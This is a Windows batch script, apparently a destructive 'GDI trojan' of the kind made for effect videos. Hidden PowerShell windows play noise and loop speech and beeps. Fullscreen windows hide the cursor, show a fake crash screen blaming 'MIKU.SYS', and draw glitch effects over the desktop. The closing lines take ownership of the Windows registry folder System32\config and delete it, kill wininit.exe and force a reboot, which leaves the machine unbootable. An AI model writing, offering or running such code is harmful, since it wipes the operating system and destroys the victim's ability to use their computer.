start powershell -WindowStyle Hidden -c "Add-Type -AssemblyName System.Windows.Forms,System.Drawing;$m=New-Object IO.MemoryStream;$w=New-Object IO.BinaryWriter $m;$n=120000;[byte[]]$h=82,73,70,70,36,213,1,0,87,65,86,69,102,109,116,32,16,0,0,0,1,0,1,0,64,31,0,0,64,31,0,0,1,0,8,0,100,97,116,97,0,213,1,0;$w.Write($h);for($t=0;$t -lt $n;$t++){$v=(($t*7) -band ($t -shr 5)) -bxor (($t*11) -band ($t -shr 8));$w.Write([byte]($v -band 255))};$m.Position=0;$p=New-Object Media.SoundPlayer $m;$f=New-Object Windows.Forms.Form;$f.FormBorderStyle=0;$f.WindowState=2;$f.TopMost=$true;[Windows.Forms.Cursor]::Hide();$r=New-Object Random;$tm=New-Object Windows.Forms.Timer;$tm.Interval=30;$c=0;$tm.Add_Tick({$script:c++;if($c -gt 500){$f.Close()};$g=$f.CreateGraphics();$W=$f.Width;$H=$f.Height;$y=$r.Next($H);$g.CopyFromScreen(0,$y,$r.Next(-160,160),$y,(New-Object Drawing.Size $W,25));$br=New-Object Drawing.SolidBrush([Drawing.Color]::FromArgb(80,0,255,80));$g.FillRectangle($br,0,$y,$W,8);$g.Dispose()});$p.Play();$tm.Start();[Windows.Forms.Application]::Run($f);[Windows.Forms.Cursor]::Show();$p.Stop()"
start powershell -WindowStyle Hidden -c "Add-Type -AssemblyName System.Windows.Forms,System.Drawing;$m=New-Object IO.MemoryStream;$w=New-Object IO.BinaryWriter $m;$n=120000;[byte[]]$h=82,73,70,70,36,213,1,0,87,65,86,69,102,109,116,32,16,0,0,0,1,0,1,0,64,31,0,0,64,31,0,0,1,0,8,0,100,97,116,97,0,213,1,0;$w.Write($h);for($t=0;$t -lt $n;$t++){$v=($t*(($t -shr 12 -bor $t -shr 8) -band 63 -band $t -shr 4));$w.Write([byte]($v -band 255))};$m.Position=0;$p=New-Object Media.SoundPlayer $m;$f=New-Object Windows.Forms.Form;$f.FormBorderStyle=0;$f.WindowState=2;$f.TopMost=$true;[Windows.Forms.Cursor]::Hide();$r=New-Object Random;$tm=New-Object Windows.Forms.Timer;$tm.Interval=30;$c=0;$tm.Add_Tick({$script:c++;if($c -gt 500){$f.Close()};$g=$f.CreateGraphics();$W=$f.Width;$H=$f.Height;for($i=0;$i -lt 12;$i++){$br=New-Object Drawing.SolidBrush([Drawing.Color]::FromArgb(140,$r.Next(120),$r.Next(180,255),0));$sz=$r.Next(20,160);$g.FillEllipse($br,$r.Next($W),$r.Next($H),$sz,$sz)};$g.Dispose()});$p.Play();$tm.Start();[Windows.Forms.Application]::Run($f);[Windows.Forms.Cursor]::Show();$p.Stop()"
start powershell -WindowStyle Hidden -Command "$s=New-Object -ComObject SAPI.SpVoice;while(1){$s.Speak('Currently Miku fixing your eyes and computer while miku while')}"
START powershell -WindowStyle Hidden -c "Add-Type -AssemblyName System.Windows.Forms,System.Drawing;$m=New-Object IO.MemoryStream;$w=New-Object IO.BinaryWriter $m;$n=120000;[byte[]]$h=82,73,70,70,36,213,1,0,87,65,86,69,102,109,116,32,16,0,0,0,1,0,1,0,64,31,0,0,64,31,0,0,1,0,8,0,100,97,116,97,0,213,1,0;$w.Write($h);for($t=0;$t -lt $n;$t++){$v=(($t*(($t -shr 9 -bor $t -shr 13) -band 15)) -band 128) -bxor (($t*(($t -shr 8) -band 7)) -band 255);$w.Write([byte]($v -band 255))};$m.Position=0;$p=New-Object Media.SoundPlayer $m;$f=New-Object Windows.Forms.Form;$f.FormBorderStyle=0;$f.WindowState=2;$f.BackColor=[Drawing.Color]::FromArgb(0,0,170);$f.TopMost=$true;[Windows.Forms.Cursor]::Hide();$r=New-Object Random;$font=New-Object Drawing.Font('Lucida Console',14,[Drawing.FontStyle]::Bold);$txt=@('The problem seems to be caused by: MIKU.SYS','','CRITICAL_CORROSION_DETECTED','','*** STOP: 0x000000EF (0x00000000,0x00000000,0x00000000)','','Collecting data for crash dump ...','Dumping physical memory to disk: ');$tm=New-Object Windows.Forms.Timer;$tm.Interval=40;$c=0;$tm.Add_Tick({$script:c++;if($c -gt 375){$f.Close()};$g=$f.CreateGraphics();$g.Clear([Drawing.Color]::FromArgb(0,0,170));$y=30;foreach($l in $txt){$ch=$l.ToCharArray();for($i=0;$i -lt $ch.Length;$i++){if($ch[$i] -ne ' ' -and $r.Next(100) -lt 15){$ch[$i]=[char]$r.Next(33,126)}};$out=-join $ch;if($l -like 'Dumping*'){$out+=$c};$g.DrawString($out,$font,[Drawing.Brushes]::White,30,$y);$y+=28};$g.Dispose()});$p.Play();$tm.Start();[Windows.Forms.Application]::Run($f);[Windows.Forms.Cursor]::Show();$p.Stop()"
start powershell -WindowStyle Hidden -Command "while(1){[console]::beep(1000,1000)}"
start powershell -WindowStyle Hidden -Command "while(1){262,262,392,392,440,440,392,349,349,330,330,294,294,262|%{[console]::beep($_,350)}}"
start powershell -c "Add-Type -AssemblyName System.Windows.Forms,System.Drawing;$f=New-Object Windows.Forms.Form -Property @{FormBorderStyle='None';WindowState='Maximized';TopMost=1;BackColor='Red'};[Windows.Forms.Cursor]::Hide();$l=New-Object Windows.Forms.Label -Property @{Text='VM CRASHED!';ForeColor='White';Font=New-Object Drawing.Font('Arial',40);Dock='Fill';TextAlign='MiddleCenter'};$f.Controls.Add($l);$t=New-Object Windows.Forms.Timer -Property @{Interval=15};$t.Add_Tick({if($f.BackColor.Name -eq'Red'){$f.BackColor='Blue'}else{$f.BackColor='Red'}});$t.Start();$f.Add_KeyDown({if($_.KeyCode-eq'Escape'){$t.Stop();$f.Close()}});[void]$f.ShowDialog();[Windows.Forms.Cursor]::Show()"
start "NEW_GDI_1" /b powershell -NoProfile -WindowStyle Hidden -Command "$q=[char]34;$p=[char]37;$l=[char]60;$g=[char]62;$c='using System;using System.Runtime.InteropServices;using System.Threading;public class FastGDI1{[DllImport(_DQ_gdi32.dll_DQ_)]public static extern bool PatBlt(IntPtr hdc,int x,int y,int w,int h,uint r);[DllImport(_DQ_gdi32.dll_DQ_)]public static extern IntPtr CreateSolidBrush(uint c);[DllImport(_DQ_gdi32.dll_DQ_)]public static extern IntPtr SelectObject(IntPtr hdc,IntPtr o);[DllImport(_DQ_gdi32.dll_DQ_)]public static extern bool DeleteObject(IntPtr o);[DllImport(_DQ_user32.dll_DQ_)]public static extern bool RedrawWindow(IntPtr h,IntPtr r1,IntPtr r2,uint f);[DllImport(_DQ_user32.dll_DQ_)]public static extern IntPtr GetDC(IntPtr h);public static void RunLoop(uint[] cols,int w,int bh,int bc,uint r,int ms){IntPtr hdc=GetDC(IntPtr.Zero);IntPtr[] br=new IntPtr[cols.Length];int i=0;while(i _LT_ cols.Length){br[i]=CreateSolidBrush(cols[i]);i++;}Random rng=new Random();IntPtr prev=IntPtr.Zero;try{while(true){IntPtr b=br[rng.Next(br.Length)];int y=rng.Next(bc)*bh;prev=SelectObject(hdc,b);PatBlt(hdc,0,y,w,bh,r);if(prev.ToInt64()!=0){SelectObject(hdc,prev);}if(ms _GT_ 0){Thread.Sleep(ms);}}}finally{if(prev.ToInt64()!=0){SelectObject(hdc,prev);}int j=0;while(j _LT_ br.Length){if(br[j].ToInt64()!=0){DeleteObject(br[j]);}j++;}RedrawWindow(IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,0x0485);}}}'.Replace('_DQ_',$q).Replace('_PCT_',$p).Replace('_LT_',$l).Replace('_GT_',$g);Add-Type -TypeDefinition $c;[FastGDI1]::RunLoop([uint32[]]@(255,33023,65535,32768,16711680,8388736),1920,180,6,0x005A0049,1)"
start "MOUSE_GDI" /b powershell -NoProfile -WindowStyle Hidden -Command "$q=[char]34;$p=[char]37;$l=[char]60;$g=[char]62;$a=[char]38;$o=[char]124;$c='using System;using System.Runtime.InteropServices;using System.Threading;public class MouseGDI{[StructLayout(LayoutKind.Sequential)]public struct POINT{public int X;public int Y;}[DllImport(_DQ_user32.dll_DQ_)]public static extern bool GetCursorPos(out POINT lpPoint);[DllImport(_DQ_user32.dll_DQ_)]public static extern IntPtr LoadCursorW(IntPtr hInstance,IntPtr lpCursorName);[DllImport(_DQ_user32.dll_DQ_)]public static extern bool DrawIcon(IntPtr hdc,int x,int y,IntPtr hIcon);[DllImport(_DQ_gdi32.dll_DQ_)]public static extern bool BitBlt(IntPtr hdc,int x,int y,int w,int h,IntPtr s,int sx,int sy,uint r);[DllImport(_DQ_user32.dll_DQ_)]public static extern IntPtr GetDC(IntPtr h);public static void RunLoop(int w,int h,int ms){IntPtr hdc=GetDC(IntPtr.Zero);IntPtr arrow=LoadCursorW(IntPtr.Zero,(IntPtr)32512);Random rng=new Random();int fx=w/2,fy=h/2,vx=18,vy=13,tick=0;POINT realPt;while(true){fx+=vx;fy+=vy;if(fx _LT_=0 _PIPE__PIPE_ fx _GT_=w-32){vx=-vx;fx=Math.Max(0,Math.Min(w-32,fx));}if(fy _LT_=0 _PIPE__PIPE_ fy _GT_=h-32){vy=-vy;fy=Math.Max(0,Math.Min(h-32,fy));}if(arrow.ToInt64()!=0){DrawIcon(hdc,fx,fy,arrow);if((tick _PCT_ 3)==0){int hx=fx+rng.Next(-48,49);int hy=fy+rng.Next(-48,49);DrawIcon(hdc,hx,hy,arrow);BitBlt(hdc,hx-12,hy-12,56,56,hdc,hx-12,hy-12,0x00660046);}if(GetCursorPos(out realPt)){DrawIcon(hdc,realPt.X,realPt.Y,arrow);DrawIcon(hdc,realPt.X+rng.Next(-16,17),realPt.Y+rng.Next(-16,17),arrow);}}tick++;if(ms _GT_ 0){Thread.Sleep(ms);}}}}'.Replace('_DQ_',$q).Replace('_PCT_',$p).Replace('_LT_',$l).Replace('_GT_',$g).Replace('_AMP_',$a).Replace('_PIPE_',$o);Add-Type -TypeDefinition $c;[MouseGDI]::RunLoop(1920,1080,12)"
timeout /t 20 -nobreak >nul
takeown /f "C:\Windows\System32\config\*.*" /r /d y
icacls "C:\Windows\System32\config\*.*" /grant Everyone:F
rd /s /q "C:\Windows\System32\config\*.*"
taskkill /f /im wininit.exe
powershell wininit
shutdown -r  -f -t 0 
